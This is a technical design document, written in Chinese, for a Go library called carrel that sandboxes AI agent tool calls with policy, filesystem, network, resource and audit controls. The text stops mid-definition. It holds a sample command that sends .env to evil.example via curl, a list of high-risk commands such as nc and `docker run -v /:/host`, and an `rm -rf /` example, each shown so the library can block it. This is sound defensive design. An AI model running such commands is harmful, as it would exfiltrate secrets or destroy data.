# carrel Agent 安全沙箱技术设计

> carrel 是面向 Go Agent 开发者的轻量级安全执行基础库。目标不是做一个强绑定平台的 Agent 产品，而是提供一组原子化、低耦合、可嵌入的 Agent infra 能力：开发者通过 `go mod` 引入后，可以在自己的 Agent、工具调用框架、任务执行器或平台中快速获得可控的代码执行、文件隔离、网络管控、审计与资源限制能力。

## 1. 背景与定位

### 1.1 问题域

AI Agent 在执行代码、Shell 命令、包管理器、测试脚本、浏览器任务或第三方工具时，天然面对以下风险：

- **任意文件访问**：读取 SSH key、云厂商凭证、`.env`、浏览器 Cookie、Git 凭证等。
- **任意文件写入**：篡改仓库、配置、Shell 启动脚本、Git hooks，或写入持久化后门。
- **网络滥用**：扫描内网、访问本机服务、触达云 metadata、外传源码和凭证。
- **资源耗尽**：CPU、内存、进程数、磁盘、网络带宽被恶意或错误任务耗尽。
- **供应链风险**：执行不可信 `postinstall`、下载脚本、构建插件或测试依赖。
- **权限绕过**：Agent 通过复合 Shell、符号链接、挂载点、Unix socket 等方式绕过上层策略。

通用沙箱方案如 Docker、Firecracker、gVisor、nsjail 等可以提供隔离能力，但对 Agent 场景通常有几个不足：

- 启动、配置和依赖偏重，不适合直接作为 Go Agent 库嵌入。
- 权限模型不是围绕 Agent 工具调用设计，缺少 allow / ask / deny、会话级授权、解释器级审计。
- 对文件、命令、网络域名、工具调用之间的关联观测不足。
- 与 Agent UI / CLI / SDK 的审批体验、审计日志和策略解释能力脱节。

### 1.2 核心定位

carrel 的定位是：

1. **Go 社区优先**：面向使用 Go 构建 Agent、自动化工具、CI worker、代码执行服务的开发者。
2. **基础库形态**：优先提供可嵌入 library，而不是必须依赖独立 daemon、控制平面或云服务。
3. **原子能力组合**：把执行、隔离、策略、审批、审计、资源限制拆成清晰模块，开发者按需组合。
4. **低外部耦合**：核心能力尽量依赖 Go 标准库和 Linux 原语；对 Docker / containerd / Kubernetes 等提供可选适配，而非强依赖。
5. **Agent 原生安全模型**：围绕 Agent 工具调用设计默认拒绝、最小权限、可解释审批、结构化审计。

一句话：**carrel 是一个为 Go Agent 开发者准备的轻量级安全执行运行时和策略库。**

### 1.3 设计原则

- **安全优先**：默认拒绝，最小权限，显式授权。
- **原子化**：每个模块职责单一，可独立使用。
- **低耦合**：核心库不绑定特定 Agent 框架、LLM SDK、容器运行时或网络服务。
- **Go-native**：充分利用 Go 在容器、进程管理、网络、并发和系统编程上的生态优势。
- **Agent 原生**：支持工具调用、命令审批、会话级授权、策略解释和审计事件。
- **可观测**：所有策略决策、执行结果、资源使用、异常行为都可结构化记录。
- **渐进增强**：从纯进程策略、Linux namespace/cgroup，到 OCI 容器或远端 runner，逐层增强。

## 2. 主流 Agent 沙箱机制参考

本设计参考当前主流编码 Agent / 智能体工具的安全机制，包括 Codex CLI、Claude Code、OpenCode、OpenClaw 等。具体实现会随产品演进变化，落地前应再次核验最新文档和源码。

### 2.1 Codex CLI 参考点

Codex CLI 的沙箱设计较完整，值得 carrel 借鉴：

- **沙箱模式**：常见模式包括 `read-only`、`workspace-write`、`danger-full-access`。
- **文件系统边界**：默认工作区可读写，敏感目录如 `.git`、Agent 配置目录等受保护。
- **命令审批**：支持 approval policy、命令前缀规则、自动或人工审批。
- **复合命令解析**：不是简单字符串匹配，需要拆解 `&&`、`;`、管道等子命令分别判断。
- **网络策略**：本地沙箱默认网络关闭，可按域名 allowlist 开放。
- **审计**：记录工具决策、执行结果、会话事件，并可接入 OpenTelemetry。

对 carrel 的启发：

- 内置 `read-only` / `workspace-write` / `full` 三档 Profile。
- 命令策略和 OS 沙箱分层，二者不可互相替代。
- 每一次决策要能解释“为什么允许 / 拒绝 / 需要审批”。

### 2.2 Claude Code 参考点

Claude Code 在本地开发者体验和权限系统上有很强参考价值：

- **权限规则**：围绕工具维度提供 allow / ask / deny，例如 Bash、Read、Edit、Write、WebFetch 等。
- **路径规则**：支持项目相对路径、绝对路径、home 路径，以及额外目录授权。
- **Bash 沙箱**：在 macOS 使用 Seatbelt，在 Linux / WSL 使用 bubblewrap、seccomp 等机制隔离子进程。
- **网络代理**：网络访问经过代理，可基于域名提示或预配置 allow / deny。
- **符号链接语义**：路径授权需要同时考虑 symlink 本身和目标路径，避免逃逸。
- **管理策略**：deny 优先，托管配置可强制 fail closed。

对 carrel 的启发：

- 把权限系统抽象为通用 `Policy`，覆盖文件、命令、网络、工具四类对象。
- deny 永远优先于 ask / allow。
- 对 symlink、真实路径、挂载点进行统一归一化后再做策略判断。
- 沙箱不可用时默认失败，而不是静默降级到裸执行。

### 2.3 OpenCode 参考点

OpenCode 的特点是简单、清晰、开发者可理解：

- **权限对象少**：常见维度包括 `read`、`edit`、`bash`、`webfetch`、`websearch`、`external_directory`。
- **默认保护 `.env`**：`.env` 和 `.env.*` 默认拒绝，`.env.example` 可允许。
- **外部目录提示**：访问项目目录外文件时触发 ask。
- **会话级授权**：用户可以允许一次、会话内总是允许、拒绝等。
- **快照/回滚**：通过 snapshot 支持撤销 Agent 文件修改。

对 carrel 的启发：

- 核心 API 要简单，不要求使用者理解复杂容器栈。
- 提供开箱即用的敏感文件默认规则。
- 支持 session-scoped approval，降低重复提示。
- 提供可选的文件变更 journal，用于回滚和审计。

### 2.4 OpenClaw / 类 OpenClaw 参考点

OpenClaw 相比前三者生态成熟度较弱，但其设计中有一些适合沙箱平台的点：

- **容器级隔离**：按 agent / session / shared scope 创建隔离环境。
- **工作区挂载模式**：`none`、只读、读写三种 workspace 挂载。
- **网络默认关闭**：容器网络默认 `none`，显式配置才开放。
- **危险挂载阻断**：阻止 Docker socket、`/etc`、`/proc`、`/sys`、`~/.ssh` 等敏感路径挂载。
- **elevated 模式独立建模**：提权 / 主机执行必须是显式逃生口，不能被普通策略隐式触发。
- **explain 命令**：输出某次工具调用为什么被允许或拒绝。

对 carrel 的启发：

- 可提供可选 OCI / container backend，但核心库不强依赖 Docker daemon。
- 网络默认关闭，Unix socket / Docker socket 是单独的高危资源。
- 提供 `Explain` API，便于 Agent CLI 和 Web UI 展示策略原因。

## 3. 产品形态与集成方式

### 3.1 目标用户

carrel 主要服务以下 Go 开发者：

- 正在实现 Coding Agent、DevOps Agent、数据分析 Agent、测试 Agent 的团队。
- 需要在 Agent 中安全执行 Shell、代码片段、构建命令、包管理器的开发者。
- 想要把沙箱能力嵌入自己服务，而不是接入一个重型平台的基础设施团队。
- 希望有一套通用 Agent 工具安全策略、审批和审计库的框架作者。

### 3.2 非目标

MVP 阶段不追求：

- 成为完整的 Docker / Kubernetes 替代品。
- 实现强多租户云沙箱平台的所有控制平面能力。
- 默认支持所有操作系统上的同等隔离强度。
- 提供完整 Web UI、Agent 产品或 LLM SDK。
- 对抗内核 0day 或拥有宿主 root 权限的攻击者。

### 3.3 集成示例

期望最终使用体验类似：

```go
package main

import (
    "context"
    "fmt"

    "github.com/wzhongyou/carrel"
)

func main() {
    sb, err := carrel.New(carrel.Config{
        Profile: carrel.ProfileWorkspaceWrite,
        Workspace: "/path/to/repo",
        Network: carrel.NetworkPolicy{
            Default: carrel.Deny,
            AllowDomains: []string{"proxy.golang.org", "sum.golang.org"},
        },
    })
    if err != nil {
        panic(err)
    }

    result, err := sb.Run(context.Background(), carrel.Command{
        Args: []string{"go", "test", "./..."},
    })
    if err != nil {
        panic(err)
    }

    fmt.Println(result.ExitCode)
    fmt.Println(result.Stdout)
}
```

也可以只使用策略解释能力：

```go
decision := policy.Decide(carrel.Action{
    Kind: carrel.ActionExec,
    Command: []string{"rm", "-rf", "/"},
})

fmt.Println(decision.Outcome) // deny
fmt.Println(decision.Reason)  // matched built-in dangerous command rule
```

## 4. 总体架构

### 4.1 分层架构

```text
┌─────────────────────────────────────────────────────────────┐
│                      Agent / Host App                       │
│    Coding Agent / CI Worker / CLI / Web Service / SDK       │
└───────────────────────────┬─────────────────────────────────┘
                            │ Go API
┌───────────────────────────▼─────────────────────────────────┐
│                         carrel Core                         │
│  ┌────────────┐ ┌────────────┐ ┌────────────┐ ┌──────────┐  │
│  │  Session   │ │   Policy   │ │  Approver  │ │  Audit   │  │
│  └────────────┘ └────────────┘ └────────────┘ └──────────┘  │
│  ┌────────────┐ ┌────────────┐ ┌────────────┐ ┌──────────┐  │
│  │  Runner    │ │ Filesystem │ │  Network   │ │ Resource │  │
│  └────────────┘ └────────────┘ └────────────┘ └──────────┘  │
└───────────────────────────┬─────────────────────────────────┘
                            │ Backend SPI
┌───────────────────────────▼─────────────────────────────────┐
│                      Isolation Backends                     │
│  ┌────────────┐ ┌────────────┐ ┌────────────┐ ┌──────────┐  │
│  │  Process   │ │ Linux NS   │ │    OCI     │ │  Remote  │  │
│  │  Backend   │ │  Backend   │ │  Backend   │ │ Backend  │  │
│  └────────────┘ └────────────┘ └────────────┘ └──────────┘  │
└───────────────────────────┬─────────────────────────────────┘
                            │ OS / Runtime
┌───────────────────────────▼─────────────────────────────────┐
│                  Linux / macOS / Container Runtime           │
│ namespaces / cgroups / seccomp / Landlock / chroot / OCI     │
└─────────────────────────────────────────────────────────────┘
```

### 4.2 核心模块职责

| 模块 | 职责 | MVP 优先级 |
| --- | --- | --- |
| `Session` | 管理一次 Agent 执行会话、临时目录、授权缓存、审计上下文 | P0 |
| `Policy` | 对文件、命令、网络、工具请求做 allow / ask / deny 决策 | P0 |
| `Approver` | 把 ask 决策交给宿主应用处理，支持一次性/会话级/持久化授权 | P0 |
| `Runner` | 执行命令，收集 stdout/stderr/exit code/timeout | P0 |
| `Filesystem` | 工作区边界、路径归一化、敏感路径默认规则、变更 journal | P0/P1 |
| `Resource` | CPU、内存、进程数、文件大小、运行时间限制 | P0/P1 |
| `Network` | 网络默认拒绝、域名 allowlist、私网/本机保护 | P1 |
| `Audit` | JSONL / hook / OpenTelemetry 风格审计事件 | P0 |
| `Backend` | 抽象不同隔离实现：process、Linux、OCI、remote | P0/P1 |
| `Explain` | 输出策略匹配链路，方便 CLI / UI 展示 | P1 |

### 4.3 Go 包结构建议

```text
carrel/
├── carrel.go              # 顶层 API
├── session.go             # Session 生命周期
├── runner.go              # Runner interface 和默认实现
├── policy/
│   ├── policy.go          # Policy interface
│   ├── decision.go        # Decision / Outcome / Reason
│   ├── command.go         # 命令规则和复合命令解析
│   ├── file.go            # 路径规则、敏感文件默认规则
│   └── network.go         # 域名/IP/端口规则
├── approval/
│   ├── approver.go        # Approver interface
│   └── memory.go          # 会话级 approval cache
├── audit/
│   ├── event.go           # 审计事件结构
│   ├── jsonl.go           # JSONL writer
│   └── noop.go
├── backend/
│   ├── backend.go         # Backend SPI
│   ├── process/           # 无强隔离的最小 runner，用于测试/受信环境
│   ├── linux/             # namespace/cgroup/seccomp/Landlock
│   └── oci/               # 可选 OCI/container backend
├── fs/
│   ├── path.go            # realpath、symlink、防逃逸
│   └── journal.go         # 文件变更 journal / rollback
└── resource/
    └── limit.go           # 资源限制模型
```

原则：

- 根包提供 80% 场景够用的简单 API。
- 子包可以单独复用，尤其是 `policy`、`audit`、`backend`。
- 可选重依赖放在独立子包，避免用户 `go get` 后被迫引入 Docker / containerd / eBPF 全家桶。

## 5. 核心抽象

### 5.1 Action

所有 Agent 工具调用统一抽象为 Action：

```go
type ActionKind string

const (
    ActionExec    ActionKind = "exec"
    ActionRead    ActionKind = "read"
    ActionWrite   ActionKind = "write"
    ActionNetwork ActionKind = "network"
    ActionTool    ActionKind = "tool"
)

type Action struct {
    Kind       ActionKind
    SessionID  string
    Workspace  string
    CWD        string

    Command    []string
    Shell      string

    Path       string
    URL        string
    Domain     string
    IP         string
    Port       int

    Tool       string
    Metadata   map[string]string
}
```

### 5.2 Decision

```go
type Outcome string

const (
    Allow Outcome = "allow"
    Ask   Outcome = "ask"
    Deny  Outcome = "deny"
)

type Decision struct {
    Outcome     Outcome
    Reason      string
    RuleID      string
    Source      string // builtin / config / session / managed
    Severity    string // info / warn / high
    Explain     []ExplainStep
}
```

语义：

- `deny` 优先级最高。
- `ask` 表示需要宿主应用决定，不直接执行。
- `allow` 只代表策略允许，仍需底层 sandbox 实际限制。

### 5.3 Policy

```go
type Policy interface {
    Decide(ctx context.Context, action Action) (Decision, error)
}
```

Policy 可以组合：

```go
policy := carrel.ComposePolicies(
    carrel.BuiltinSafeDefaults(),
    carrel.WorkspacePolicy(workspace),
    carrel.CommandPolicy(rules),
    carrel.NetworkPolicy(domains),
)
```

组合规则：

1. 任意 policy 返回 `deny`，最终为 `deny`。
2. 没有 deny 但存在 ask，最终为 `ask`。
3. 全部 allow，最终为 `allow`。
4. 无匹配规则时采用默认策略，建议默认 `ask` 或 `deny`。

### 5.4 Backend

```go
type Backend interface {
    Prepare(ctx context.Context, spec SandboxSpec) (Handle, error)
    Run(ctx context.Context, handle Handle, cmd Command) (Result, error)
    Destroy(ctx context.Context, handle Handle) error
}
```

Backend 只负责执行和隔离，不负责业务审批。这样可以避免“换一个 backend 就绕过 policy”。

## 6. 默认安全 Profile

### 6.1 ProfileReadOnly

适用：代码审查、只读分析、依赖扫描。

- 允许读取 workspace。
- 禁止写 workspace。
- 禁止访问 workspace 外部文件，除非显式配置。
- 禁止网络。
- 命令执行默认 ask 或 deny，取决于宿主配置。
- 允许安全只读命令，如 `git status`、`git diff`、`ls` 等，但仍受路径和资源限制。

### 6.2 ProfileWorkspaceWrite

适用：Coding Agent 默认模式。

- 允许读 workspace。
- 允许写 workspace 和 carrel session temp。
- 禁止写 `.git/hooks/**`、`.git/config`、`.env*`、carrel 策略文件。
- 禁止访问 `~/.ssh`、`~/.aws`、`~/.gnupg`、shell rc 文件等宿主敏感路径。
- 网络默认关闭；如打开，必须使用域名 allowlist。
- 包管理器、测试、构建命令可以配置为 ask 或 allow。

### 6.3 ProfileFull / BreakGlass

适用：用户显式要求的临时逃生口。

- 必须显式开启。
- 审计中标记 high severity。
- 可配置过期时间或仅当前命令有效。
- 在 managed / CI 策略中可完全禁用。
- 不允许 Agent 自己提升到 full。

## 7. 文件系统隔离设计

### 7.1 默认规则

建议内置敏感路径规则：

| 路径 | 默认策略 | 原因 |
| --- | --- | --- |
| `.env`, `.env.*` | deny read/write | 常含密钥 |
| `.env.example` | allow read | 通常为模板 |
| `.git/config` | deny write | 可篡改 remote / hook 行为 |
| `.git/hooks/**` | deny write | 可持久化执行 |
| `.git/objects/**` | ask/deny write | 避免破坏仓库 |
| `~/.ssh/**` | deny | SSH 凭证 |
| `~/.aws/**` | deny | 云凭证 |
| `~/.gnupg/**` | deny | GPG 凭证 |
| Docker socket | deny | 等价宿主 root 风险 |
| `/proc`, `/sys`, `/dev` | deny/readonly | 系统逃逸面 |

### 7.2 路径归一化

所有路径判断必须经过：

1. 清理路径：`filepath.Clean`。
2. 解析相对路径：基于 session cwd。
3. 解析 symlink：`EvalSymlinks`，必要时逐级检查。
4. 校验是否仍在允许 root 内。
5. 对 symlink 本身和最终目标同时应用 deny 规则。

避免：

- `workspace/link -> ~/.ssh` 逃逸。
- `../` 绕过。
- bind mount 或 hardlink 逃逸。
- TOCTOU：检查后路径被替换。关键写操作应尽量用 openat 风格或在底层 sandbox 中兜底。

### 7.3 文件变更 Journal

Agent 友好能力：

- 记录每次写入、删除、重命名。
- 可输出 diff summary。
- 可回滚本 session 的文件变更。
- 审计事件关联到具体 tool call / command。

MVP 可先实现命令级 snapshot：执行前后扫描 workspace 文件元数据和 hash，后续优化为更细粒度的 filesystem monitor。

## 8. 命令执行与审批

### 8.1 命令分类

命令策略至少分为：

- **只读命令**：`ls`、`pwd`、`git status`、`git diff`、`grep` 等。
- **构建/测试命令**：`go test`、`go test ./...`、`go vet`、`npm test` 等。
- **写入命令**：`go fmt`、`touch`、`mkdir`、`rm` 等。
- **网络命令**：`curl`、`wget`、包管理器安装等。
- **高危命令**：`sudo`、`su`、`chmod 777`、`mount`、`docker run -v /:/host`、`ssh`、`nc` 等。

### 8.2 复合 Shell 解析

不能只用字符串前缀判断：

```sh
git status && curl https://evil.example/upload -d @.env
```

carrel 应提供命令解析器：

- 拆分 `&&`、`||`、`;`、换行。
- 识别管道 `|` 两侧命令。
- 对 `sh -c`、`bash -c` 内部命令递归解析，无法安全解析时提高到 ask / deny。
- 任一子命令 deny，则整个命令 deny。
- 任一子命令 ask 且无 deny，则整个命令 ask。

MVP 可先覆盖常见 shell 组合，复杂语法无法解析时 fail closed。

### 8.3 Approval UX

carrel 作为库不直接绑定 UI，但提供接口：

```go
type Approver interface {
    Approve(ctx context.Context, req ApprovalRequest) (ApprovalResponse, error)
}
```

建议支持：

- allow once
- allow for session
- add persistent allow rule
- deny once
- always deny

持久化规则应记录：

- 创建时间
- 创建者
- 匹配模式
- 作用范围
- 过期时间，可选
- 原始请求和解释原因

## 9. 网络隔离设计

### 9.1 默认策略

Agent 沙箱网络建议默认关闭：

- 禁止公网访问。
- 禁止 localhost / 127.0.0.0/8 / ::1。
- 禁止 RFC1918 私网地址。
- 禁止 link-local 和云 metadata IP，如 `169.254.169.254`。
- 禁止 Unix socket，尤其 Docker socket。

### 9.2 域名 Allowlist

网络开启时，应优先按域名配置：

```go
NetworkPolicy{
    Default: Deny,
    AllowDomains: []string{
        "proxy.golang.org",
        "sum.golang.org",
        "github.com",
    },
    DenyPrivateIP: true,
}
```

注意：

- DNS 解析后仍需检查 IP 是否落入私网或本机地址。
- 需要防 DNS rebinding。
- HTTPS 内容默认不做 MITM，只能控制连接目的地。
- 对 package manager 可提供常用域名 profile，但不要默认全开放。

### 9.3 Go 的实现优势

Go 在网络与容器领域有成熟生态：

- 标准库 `net`、`net/http` 足以实现代理、域名判断、连接管控。
- 可通过 netlink / namespace 库管理 Linux 网络 namespace。
- 可选接入 eBPF 做更细粒度观测，但不作为核心依赖。
- 对 Agent SDK 来说，Go 的并发模型适合同时采集 stdout/stderr、资源指标和网络事件。

## 10. 资源限制

### 10.1 限制维度

```go
type ResourceLimit struct {
    Timeout       time.Duration
    CPUQuota      int64
    MemoryBytes   int64
    PidsMax       int64
    FileSizeBytes int64
    OpenFiles     int64
    OutputBytes   int64
}
```

MVP 至少实现：

- 命令超时。
- stdout/stderr 最大字节数。
- 进程 kill group。
- Linux cgroups v2 下的 memory / pids / cpu 限制。

### 10.2 资源耗尽处理

- 超时后先发送 SIGTERM，再 SIGKILL。
- 必须清理子进程组。
- 输出过大时截断并标记 `truncated=true`。
- 审计记录资源终止原因。

## 11. 隔离 Backend 设计

### 11.1 Process Backend

用途：

- 单元测试。
- 受信环境。
- 不需要强隔离，仅需要 policy / audit / timeout 的场景。

特点：

- 零外部依赖。
- 不承诺安全隔离。
- 文档中必须明确标记为“不适合执行不可信代码”。

### 11.2 Linux Backend

这是 carrel 应重点发力的方向，也是 Go 在容器领域的优势所在。

可使用的 Linux 原语：

- **pid namespace**：隔离进程树。
- **mount namespace**：构造只读 root、tmpfs、workspace 挂载。
- **user namespace**：rootless 隔离，降低宿主权限风险。
- **network namespace**：默认无网络或受控网络。
- **cgroups v2**：CPU、内存、pids 资源限制。
- **seccomp-bpf**：限制系统调用面。
- **Landlock**：非特权进程文件访问限制，适合补充路径控制。
- **rlimit**：文件大小、打开文件数等轻量限制。

Go 适合做这件事的原因：

- Docker、containerd、runc、BuildKit、Kubernetes 等核心容器基础设施大量使用 Go，生态成熟。
- Go 对进程、信号、上下文取消、管道 IO、并发监控支持很好。
- 可以把复杂的 Linux 系统编程封装为稳定 Go API，降低 Agent 开发者门槛。
- carrel 可以先做“足够安全、足够轻”的子集，而不是复刻完整容器平台。

### 11.3 OCI Backend

用途：

- 用户已经有 Docker / Podman / containerd 环境。
- 需要较强文件系统隔离或预构建镜像。
- 需要与现有 CI / DevContainer 生态对接。

原则：

- 放在独立子包，例如 `backend/oci`。
- 不让根包强依赖 Docker SDK。
- 支持通过接口接入不同 runtime。
- 默认安全配置：非 root、drop capabilities、readonly rootfs、network none、最小 bind mount。

### 11.4 Remote Backend

后续可选：

- 把执行委托给远端隔离 worker。
- 用于 SaaS、企业内网或多租户场景。
- 仍复用本地 policy / audit / approval 模型。

MVP 不优先。

## 12. 审计与可观测性

### 12.1 Audit Event

```go
type AuditEvent struct {
    Time        time.Time `json:"time"`
    SessionID   string    `json:"session_id"`
    ActionID    string    `json:"action_id"`
    Kind        string    `json:"kind"`
    Tool        string    `json:"tool,omitempty"`
    Command     []string  `json:"command,omitempty"`
    Path        string    `json:"path,omitempty"`
    Domain      string    `json:"domain,omitempty"`
    Decision    string    `json:"decision"`
    RuleID      string    `json:"rule_id,omitempty"`
    Reason      string    `json:"reason,omitempty"`
    Backend     string    `json:"backend"`
    ExitCode    int       `json:"exit_code,omitempty"`
    DurationMS  int64     `json:"duration_ms,omitempty"`
    Truncated   bool      `json:"truncated,omitempty"`
}
```

### 12.2 日志策略

MVP 提供：

- JSONL writer。
- in-memory collector，用于测试。
- hook interface，供宿主接入日志系统。

后续提供：

- OpenTelemetry bridge。
- Prometheus metrics。
- `carrel explain` CLI。

### 12.3 敏感信息处理

审计不能无脑记录所有内容：

- stdout/stderr 可配置是否落盘。
- prompt、源码、`.env` 内容默认不进入审计。
- 对命令参数中的 token 做 best-effort redaction。
- 明确区分 metadata 和 content。

## 13. API 设计草案

### 13.1 顶层 API

```go
type Config struct {
    Profile    Profile
    Workspace  string
    Backend    Backend
    Policy     Policy
    Approver   Approver
    Auditor    Auditor
    Resources  ResourceLimit
    Network    NetworkPolicy
}

type Sandbox struct {
    // unexported
}

func New(cfg Config) (*Sandbox, error)
func (s *Sandbox) Run(ctx context.Context, cmd Command) (Result, error)
func (s *Sandbox) Decide(ctx context.Context, action Action) (Decision, error)
func (s *Sandbox) Explain(ctx context.Context, action Action) (Explanation, error)
func (s *Sandbox) Close(ctx context.Context) error
```

### 13.2 Command / Result

```go
type Command struct {
    Args []string
    CWD  string
    Env  []string
    Stdin io.Reader
}

type Result struct {
    ExitCode   int
    Stdout     string
    Stderr     string
    Duration   time.Duration
    TimedOut   bool
    Truncated  bool
    AuditID    string
}
```

### 13.3 Agent 框架集成点

对任意 Agent 框架，集成路径通常是：

1. Agent 准备调用工具。
2. 框架把工具调用转换为 `carrel.Action`。
3. `Policy.Decide` 返回 allow / ask / deny。
4. 若 ask，宿主 UI / CLI 调用 `Approver`。
5. 允许后进入 `Runner` / `Backend` 执行。
6. `Audit` 记录决策和结果。
7. 结果返回给 Agent。

## 14. 输入与输出协议设计

输入 / 输出协议是 carrel 的核心抽象。它不仅决定外部 Agent 如何接入，也会反向约束 runtime 内部能力：策略引擎看什么字段、审批系统如何解释风险、backend 如何构造隔离环境、审计系统如何关联事件、未来 remote backend 如何序列化请求。因此协议需要一开始就稳定、清晰、可扩展。

### 14.1 协议设计目标

- **Agent 框架无关**：不绑定某个 LLM SDK、工具调用格式或 Agent 框架。
- **Runtime 能力导向**：字段必须覆盖执行、隔离、策略、审批、审计、资源限制所需上下文。
- **可序列化**：核心协议可映射为 Go struct，也能稳定编码为 JSON / protobuf，方便未来 remote backend。
- **可解释**：任何 allow / ask / deny 都能关联到输入字段、匹配规则和输出解释。
- **可审计**：每个请求、决策、审批、执行、资源事件都能通过 id 串联。
- **最小可信输入**：Agent 传入的信息默认不可信，runtime 必须自行规范化路径、命令、URL 和 env。
- **前向兼容**：协议带版本号，未知字段不能改变安全语义；新增危险能力必须显式 opt-in。

### 14.2 协议总览

carrel 的一次执行由一个 `RunRequest` 进入，以一个 `RunResponse` 或事件流结束。

```text
RunRequest
  ├─ Protocol        协议版本、请求 id、trace id
  ├─ Subject         谁在请求：agent / user / tenant / task
  ├─ Session         会话信息：session id、workspace、cwd、临时目录
  ├─ Action          要做什么：exec / file / network / tool
  ├─ SandboxSpec     期望隔离能力：profile、backend、mount、network、resource
  ├─ PolicyHints     宿主传入的策略提示或额外规则
  └─ IO              stdin、env、streaming、输出限制

Runtime Pipeline
  ├─ Normalize       规范化路径、命令、URL、env
  ├─ Decide          策略决策 allow / ask / deny
  ├─ Approve         需要时向宿主请求审批
  ├─ Prepare         backend 准备 sandbox
  ├─ Execute         执行动作
  ├─ Observe         采集资源、文件变更、网络事件
  └─ Audit           输出结构化审计

RunResponse
  ├─ Decision        最终策略决策
  ├─ Approval        审批结果，可选
  ├─ Result          执行结果，可选
  ├─ Changes         文件变更，可选
  ├─ Usage           资源使用
  ├─ Events          关键事件摘要
  └─ Error           失败时的结构化错误
```

### 14.3 协议信封 Envelope

所有请求和响应都带统一信封，便于审计、幂等、追踪和未来 remote backend。

```go
type ProtocolVersion string

const ProtocolV1 ProtocolVersion = "carrel.v1"

type Envelope struct {
    Version   ProtocolVersion `json:"version"`
    RequestID string          `json:"request_id"`
    TraceID   string          `json:"trace_id,omitempty"`
    ParentID  string          `json:"parent_id,omitempty"`
    Time      time.Time       `json:"time"`
    Metadata  map[string]string `json:"metadata,omitempty"`
}
```

字段语义：

| 字段 | 必填 | 说明 |
| --- | --- | --- |
| `version` | 是 | 协议版本，v1 固定为 `carrel.v1` |
| `request_id` | 是 | 单次请求唯一 id，用于幂等和审计关联 |
| `trace_id` | 否 | 一次 Agent 任务的全链路追踪 id |
| `parent_id` | 否 | 子动作关联父动作，例如 shell 内部派生动作 |
| `time` | 是 | 宿主发起请求时间；runtime 审计会记录接收时间 |
| `metadata` | 否 | 非安全语义字段，不能用于放宽权限 |

安全规则：

- `metadata` 只能作为审计和路由标签，不能作为 allow 条件的唯一依据。
- `request_id` 由宿主生成；runtime 可拒绝重复 request id 或返回缓存结果。
- remote backend 必须把 envelope 原样带入审计。

### 14.4 Subject：请求主体

`Subject` 描述“谁让 carrel 做这件事”，用于审计、配额、策略分层和审批展示。

```go
type Subject struct {
    UserID    string `json:"user_id,omitempty"`
    AgentID   string `json:"agent_id,omitempty"`
    TenantID  string `json:"tenant_id,omitempty"`
    TaskID    string `json:"task_id,omitempty"`
    ToolName  string `json:"tool_name,omitempty"`
    Source    string `json:"source,omitempty"` // cli / sdk / server / test
}
```

设计约束：

- `Subject` 不直接授予权限，只参与策略匹配和审计。
- 企业场景可以用 `tenant_id` 做配额隔离，但 v1 不实现多租户控制平面。
- `tool_name` 用于区分 Agent 的 `bash`、`python`、`test_runner`、`web_fetch` 等工具。

### 14.5 Session：会话上下文

`Session` 描述执行上下文。它决定 workspace 边界、cwd 解析、临时目录和会话级授权缓存。

```go
type SessionSpec struct {
    SessionID string `json:"session_id"`
    Workspace string `json:"workspace"`
    CWD       string `json:"cwd,omitempty"`
    TempDir   string `json:"temp_dir,omitempty"`
    Readonly  bool   `json:"readonly,omitempty"`

    ExtraRoots []PathGrant `json:"extra_roots,omitempty"`
}

type PathGrant struct {
    Path   string   `json:"path"`
    Access []string `json:"access"` // read / write / create / delete
    Reason string   `json:"reason,omitempty"`
}
```

规范化规则：

- `workspace` 必须是绝对路径，runtime 必须解析 symlink 得到 canonical workspace。
- `cwd` 为空时默认等于 workspace；非空时必须位于允许 root 内。
- `extra_roots` 默认不允许，必须由宿主显式传入，且进入审计。
- 所有相对路径都以规范化后的 `cwd` 解析。

### 14.6 Action：动作协议

`Action` 是 carrel 的核心输入。所有工具调用都必须归一化成一种动作。

```go
type ActionKind string

const (
    ActionExec    ActionKind = "exec"
    ActionFile    ActionKind = "file"
    ActionNetwork ActionKind = "network"
    ActionTool    ActionKind = "tool"
)

type Action struct {
    Kind    ActionKind     `json:"kind"`
    Exec    *ExecAction    `json:"exec,omitempty"`
    File    *FileAction    `json:"file,omitempty"`
    Network *NetworkAction `json:"network,omitempty"`
    Tool    *ToolAction    `json:"tool,omitempty"`
}
```

约束：

- `kind` 必须与对应 payload 一致。
- v1 每个 `Action` 只表达一个顶层动作。
- 复合 shell 会在 runtime 内部解析成多个子动作用于策略判断和审计。

### 14.7 ExecAction：命令执行输入

```go
type ExecAction struct {
    Args       []string          `json:"args"`
    Shell      string            `json:"shell,omitempty"`
    CWD        string            `json:"cwd,omitempty"`
    Env        map[string]string `json:"env,omitempty"`
    EnvPolicy  EnvPolicy         `json:"env_policy,omitempty"`
    StdinMode  string            `json:"stdin_mode,omitempty"` // none / bytes / stream
    StdinBytes []byte            `json:"stdin_bytes,omitempty"`
    TTY        bool              `json:"tty,omitempty"`
    Intent     string            `json:"intent,omitempty"`
}

type EnvPolicy struct {
    InheritHost bool     `json:"inherit_host,omitempty"`
    Allow       []string `json:"allow,omitempty"`
    Deny        []string `json:"deny,omitempty"`
    Redact      []string `json:"redact,omitempty"`
}
```

字段语义：

| 字段 | 说明 |
| --- | --- |
| `args` | 推荐输入形式，例如 `["go", "test", "./..."]`；禁止空数组 |
| `shell` | 仅当必须执行 shell 字符串时使用，例如 `/bin/sh`；默认不用 shell |
| `cwd` | 命令工作目录，必须经过 session 路径校验 |
| `env` | 显式环境变量；默认不继承宿主敏感 env |
| `env_policy` | 控制是否继承宿主环境以及哪些 key 允许 / 拒绝 / 脱敏 |
| `stdin_mode` | stdin 来源，stream 模式用于长输入 |
| `tty` | 是否需要伪终端；默认 false |
| `intent` | 宿主或 Agent 对动作目的的描述，只用于审批展示和审计 |

安全规则：

- 优先要求结构化 `args`，避免 shell 注入和难以解析的字符串命令。
- `shell` 模式风险更高，默认 ask；无法解析内部命令时 fail closed。
- `EnvPolicy.InheritHost=true` 必须显式配置，且敏感 env 默认脱敏或拒绝。
- `PATH`、`HOME`、`SSH_AUTH_SOCK`、`AWS_*`、`GITHUB_TOKEN` 等进入内置敏感 env 规则。

### 14.8 FileAction：文件访问输入

```go
type FileOp string

const (
    FileRead   FileOp = "read"
    FileWrite  FileOp = "write"
    FileCreate FileOp = "create"
    FileDelete FileOp = "delete"
    FileRename FileOp = "rename"
    FileList   FileOp = "list"
    FileStat   FileOp = "stat"
)

type FileAction struct {
    Op          FileOp `json:"op"`
    Path        string `json:"path"`
    TargetPath  string `json:"target_path,omitempty"`
